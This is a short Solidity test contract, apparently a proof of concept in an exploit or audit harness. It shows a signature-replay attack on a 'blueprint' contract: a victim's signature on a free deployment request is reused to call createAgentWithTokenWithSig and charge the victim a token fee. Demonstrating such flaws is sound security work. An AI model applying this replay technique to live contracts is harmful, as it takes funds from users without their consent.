// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L02_r2 is ExhibitHarness {
    uint256 constant COST = 100e18;
    address constant ATTACKER = address(0xBAD);
    bytes32 constant PID = bytes32(uint256(0x1234));
    string constant PROP = "proposal";
    string constant URL = "app.crestal.network";

    address victim;

    function _setup() private {
        victim = vm.addr(0xA11CE);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _setup();

        _victim(victim);
        _attacker(ATTACKER);

        // Victim signs a (free) deployment request digest, as in the documented gasless flow.
        bytes32 digest = blueprint.getRequestDeploymentDigest(PID, PROP, URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 before = mockToken.balanceOf(victim);

        // Attacker replays the same signature into createAgentWithTokenWithSig, which
        // shares the identical digest but charges the victim a create-agent fee.
        vm.prank(ATTACKER);
        blueprint.createAgentWithTokenWithSig(PID, PROP, address(0), URL, address(mockToken), sig);

        assertEq(mockToken.balanceOf(victim), before - COST, "victim was not charged");
    }
}
